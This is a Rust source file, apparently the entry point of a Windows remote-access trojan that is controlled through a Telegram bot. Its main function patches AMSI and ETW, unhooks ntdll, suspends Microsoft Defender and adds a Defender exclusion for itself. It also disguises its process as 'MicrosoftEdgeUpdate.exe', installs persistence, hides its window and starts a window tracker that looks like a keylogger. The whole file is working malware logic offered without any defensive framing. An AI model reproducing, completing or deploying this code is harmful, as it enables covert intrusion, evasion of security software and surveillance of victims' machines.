#![windows_subsystem = "windows"]
mod config;
mod sysinfo;
mod core;
mod features;
mod telegram;
mod commands;

use std::thread;
use std::time::Duration;
use windows::core::PCWSTR;

fn gen_name() -> String {
    use std::time::SystemTime;
    let mut state = SystemTime::now()
        .duration_since(SystemTime::UNIX_EPOCH)
        .unwrap_or_default()
        .as_nanos() as u64;
    let chars = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789";
    let mut name = String::new();
    for _ in 0..12 {
        state = state.wrapping_mul(6364136223846793005).wrapping_add(1442695040888963407);
        let idx = ((state >> 32) as usize) % chars.len();
        name.push(chars.as_bytes()[idx] as char);
    }
    name
}

fn main() {
    let persist_name = gen_name();

    // FIX: get REAL exe path BEFORE PEB rename corrupts current_exe()
    let real_exe_path = std::env::current_exe()
        .map(|p| p.to_string_lossy().to_string())
        .unwrap_or_default();

    // mutex
    let mutex_name = format!("Global\\{}", gen_name());
    let wname: Vec<u16> = mutex_name.encode_utf16().chain(std::iter::once(0)).collect();
    unsafe {
        use windows::Win32::System::Threading::{OpenMutexW, CreateMutexW, SYNCHRONIZATION_ACCESS_RIGHTS};
        if OpenMutexW(SYNCHRONIZATION_ACCESS_RIGHTS(0x00100000), false, PCWSTR(wname.as_ptr())).is_ok() {
            return;
        }
        if let Ok(h) = CreateMutexW(None, true, PCWSTR(wname.as_ptr())) {
            let _ = h;
        }
    }

    if !core::defense::safe_to_run() { return; }

    unsafe {
        core::defense::patch_amsi_etw();
        core::defense::hide_threads();
        core::defense::unhook_ntdll();
    }

    core::defense::suspend_defender_engine();

    if let Ok(exe) = std::env::current_exe() {
        if let Some(path) = exe.to_str() {
            core::defense::add_defender_exclusion(path);
        }
    }

    let _ = core::defense::protect_process();
    // PEB rename AFTER we've captured real_exe_path
    core::defense::rename_peb("MicrosoftEdgeUpdate.exe");

    // pass REAL path to persistence — not the PEB-corrupted one
    features::persist::setup_persistence(&persist_name, &real_exe_path);
    // store name for cleanup on #kill
    let name_file = format!("{}\\pers_name", std::env::var("LOCALAPPDATA").unwrap_or_default());
    let _ = std::fs::write(&name_file, &persist_name);
    // store name for cleanup on #kill
    let name_file = format!("{}\\pers_name", std::env::var("LOCALAPPDATA").unwrap_or_default());
    let _ = std::fs::write(&name_file, &persist_name);

    unsafe {
        use windows::Win32::System::Console::GetConsoleWindow;
        use windows::Win32::UI::WindowsAndMessaging::{ShowWindow, SW_HIDE};
        let hwnd = GetConsoleWindow();
        if hwnd.0 != 0 { let _ = ShowWindow(hwnd, SW_HIDE); }
    }

    let client_for_kl = reqwest::blocking::Client::new();
    features::window_tracker::start_window_tracker(client_for_kl);

    thread::spawn(|| { telegram::poll_bot(); });

    loop { thread::sleep(Duration::from_secs(60)); }
}
